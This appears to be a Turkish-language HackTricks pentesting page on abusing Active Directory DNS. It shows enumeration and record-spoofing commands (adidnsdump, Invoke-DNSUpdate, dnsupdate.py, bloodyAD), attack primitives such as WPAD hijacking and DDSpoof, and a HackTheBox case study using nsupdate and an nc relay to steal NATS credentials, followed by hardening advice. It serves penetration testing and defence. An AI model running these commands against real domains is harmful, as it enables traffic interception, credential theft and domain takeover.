# <span class="translation-source-anchor" id="ad-dns-records"></span>AD DNS Kayıtları

{{#include ../../banners/hacktricks-training.md}}

Varsayılan olarak Active Directory'deki **herhangi bir kullanıcı** , Alan Adı veya Orman DNS bölgelerindeki **tüm DNS kayıtlarını listeleyebilir** ; bu, bölge aktarımına benzer (kullanıcılar, AD ortamında bir DNS bölgesinin alt nesnelerini listeleyebilir).

[**adidnsdump**](https://github.com/dirkjanm/adidnsdump) aracı, iç ağları keşif amacıyla bölgedeki **tüm DNS kayıtlarını** **listelemeyi** ve **dışa aktarmayı** sağlar iç ağlar hakkında.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0 (Nisan 2025); JSON/Greppable (`--json`) çıktısı, çok iş parçacıklı DNS çözümlemesi ve LDAPS'ye bağlanırken TLS 1.2/1.3 desteği ekler.  

Daha fazla bilgi için [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup> okuyun.

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>Kayıt oluşturma / değiştirme (ADIDNS sahteciliği)

**Kimliği Doğrulanmış Kullanıcılar** grubu, varsayılan olarak bölgenin DACL'sinde **Alt Öğe Oluştur** iznine sahip olduğundan, herhangi bir etki alanı hesabı (veya bilgisayar hesabı) ek kayıtlar kaydedebilir. Bu, trafiği ele geçirmek, NTLM aktarmasını zorlamak, hatta etki alanının tamamını ele geçirmek için kullanılabilir.

### PowerMad / Invoke-DNSUpdate (PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py (Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(dnsupdate.py, Impacket ≥0.12.0 ile birlikte gelir)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>Yaygın saldırı yöntemleri

1. **Joker karakterli kayıt** – `*.<zone>` AD DNS sunucusunu, LLMNR/NBNS sahteciliğine benzer şekilde kurumsal çapta yanıt veren bir sunucuya dönüştürür. NTLM karmalarını yakalamak veya LDAP/SMB'ye aktarmak için kötüye kullanılabilir. (WINS aramasının devre dışı bırakılmış olması gerekir.)<sup>[[1]](#references)</sup>    
2. **WPAD ele geçirme** – `wpad` kaydı (veya Global-Query-Block-List'i atlatmak için saldırganın ana bilgisayarını gösteren bir **NS** kaydı) ekleyin ve kimlik bilgilerini toplamak için giden HTTP isteklerini şeffaf bir proxy üzerinden yönlendirin. Microsoft, joker karakter/DNAME atlatma yöntemlerine yama yaptı (CVE-2018-8320), ancak **NS kayıtları hâlâ çalışıyor**.<sup>[[1]](#references)</sup>    
3. **Eski girdiyi ele geçirme** – Bir zamanlar bir iş istasyonuna ait olan IP adresini sahiplenin; ilişkili DNS kaydı çözülmeye devam edeceğinden, DNS'ye hiç dokunmadan kaynak tabanlı kısıtlanmış temsilci atama veya Shadow Credentials saldırıları gerçekleştirilebilir.    
4. **DHCP → DNS sahteciliği** – Varsayılan bir Windows DHCP+DNS dağıtımında, aynı alt ağdaki kimliği doğrulanmamış bir saldırgan, dinamik DNS güncellemelerini tetikleyen sahte DHCP istekleri göndererek mevcut tüm A kayıtlarının (Etki Alanı Denetleyicileri dâhil) üzerine yazabilir (Akamai “DDSpoof”, 2023).  Bu, Kerberos/LDAP üzerinden makine-aradaki-adam saldırısına olanak tanır ve etki alanının tamamen ele geçirilmesine yol açabilir.<sup>[[2]](#references)</sup>    
5. **Certifried (CVE-2022-26923)** – Denetiminizdeki bir makine hesabının `dNSHostName` değerini değiştirin, eşleşen bir A kaydı oluşturun, ardından DC'yi taklit etmek için bu adla bir sertifika isteyin. **Certipy** veya **BloodyAD** gibi araçlar bu süreci tamamen otomatikleştirir.  

[serileştirilmiş hedef bilgilerini](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073) içeren bir AD DNS kaydı, koşullu bir aktarma zincirinin parçası olabilir: çağıranın kayıt oluşturma haklarına, hedef bilgisayarın bu ada kimlik doğrulaması yapmasını sağlayan bir zorlama yoluna ve ortaya çıkan kimlik doğrulamasını kabul eden bir aktarma hedefi gerekir. Hedef protokolü ayrıca değerlendirin; gelen bağlantıdaki SMB imzalama, HTTPS WinRM hedefinin aktarmayı kabul edip etmediğini tek başına belirlemez. Yama düzeyi, ad işleme biçimi, Genişletilmiş Koruma ve hizmet yapılandırması sonucu değiştirebilir.

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>Eski dinamik kayıtlar yoluyla iç hizmetin ele geçirilmesi (NATS vaka incelemesi)

Dinamik güncellemeler tüm kimliği doğrulanmış kullanıcılara açık kaldığında, **kayıttan kaldırılmış bir hizmet adı yeniden alınarak saldırganın altyapısına yönlendirilebilir**. Mirage HTB DC, DNS temizlemesinin ardından `nats-svc.mirage.htb` ana bilgisayar adını açığa çıkardı; dolayısıyla düşük ayrıcalıklı herhangi bir kullanıcı şunları yapabilirdi:<sup>[[3]](#references)</sup>

1. **Kaydın bulunmadığını doğrulayıp** SOA bilgisini `dig` ile öğrenmek:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **Kaydı yeniden oluşturup** kontrol ettikleri harici/VPN arayüzüne yönlendirmek:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **Düz metin hizmetini taklit etmek**. NATS istemcileri kimlik bilgilerini göndermeden önce bir `INFO { ... }` başlığı görmeyi bekler; bu nedenle gerçek aracıdan alınan geçerli bir başlığı kopyalamak sırları ele geçirmek için yeterlidir:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

Ele geçirilmiş adı çözen her istemci, JSON `CONNECT` çerçevesini (`"user"`/`"pass"` dahil) hemen dinleyiciye sızdırır. Saldırgan ana bilgisayarında resmî `nats-server -V` ikilisini çalıştırmak, günlüklerdeki gizleme özelliğini devre dışı bırakmak ya da oturumu Wireshark ile dinlemek aynı düz metin kimlik bilgilerini verir; çünkü TLS isteğe bağlıydı.

4. **Ele geçirilen kimlik bilgileriyle ilerleyin** – Mirage'da çalınan NATS hesabı JetStream erişimi sağladı; bu da yeniden kullanılabilir AD kullanıcı adları/parolaları içeren geçmiş kimlik doğrulama olaylarını açığa çıkardı.

Bu örüntü, güvenli olmayan TCP el sıkışmalarına dayanan ve AD ile tümleşik her hizmet için geçerlidir (HTTP API'leri, RPC, MQTT vb.): DNS kaydı ele geçirildiğinde saldırgan hizmetin kendisi hâline gelir.
Aracı tarafındaki numaralandırma ve kalıcı mesaj iş akışı için bkz. [NATS / JetStream sızma testi](../../network-services-pentesting/4222-pentesting-nats.md).

---

## <span class="translation-source-anchor" id="detection--hardening"></span>Tespit ve sıkılaştırma

* Hassas bölgelerde **Kimliği Doğrulanmış Kullanıcılar** için *Tüm alt nesneleri oluştur* hakkını engelleyin ve dinamik güncellemeleri DHCP tarafından kullanılan özel bir hesaba devredin.
* Dinamik güncellemeler gerekiyorsa bölgeyi **Yalnızca güvenli** olarak ayarlayın ve DHCP'de **Ad Koruması** özelliğini etkinleştirerek yalnızca kaydın sahibi olan bilgisayar nesnesinin kendi kaydının üzerine yazabilmesini sağlayın.
* DNS Sunucusu 257/252 (dinamik güncelleme) ve 770 (bölge aktarımı) olay kimliklerini ve `CN=MicrosoftDNS,DC=DomainDnsZones` üzerindeki LDAP yazma işlemlerini izleyin.
* Tehlikeli adları (`wpad`, `isatap`, `*`) kasıtlı olarak zararsız bir kayıtla veya Genel Sorgu Engelleme Listesi aracılığıyla engelleyin.
* DNS sunucularını güncel yamalarla koruyun; örneğin CVE-2024-26224 ve CVE-2024-26231 RCE açıkları **CVSS 9.8** puanına ulaştı ve Etki Alanı Denetleyicilerine karşı uzaktan istismar edilebilir.  



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [ADIDNS Yeniden Ele Alınıyor - WPAD, GQBL ve Daha Fazlası](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018; joker karakter/WPAD saldırıları için hâlâ fiilî başvuru kaynağı)
- [2] [DHCP DNS Dinamik Güncellemelerini Kötüye Kullanarak DNS Kayıtlarını Sahteleme](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (Aralık 2023)
- [3] [HackTheBox Mirage: NFS Sızıntılarını, Dinamik DNS Kötüye Kullanımını, NATS Kimlik Bilgisi Hırsızlığını, JetStream Sırlarını ve Kerberoasting'i Zincirleme](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [Bölgeye Giriş: adidnsdump kullanarak Active Directory DNS'ini dökümleme](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
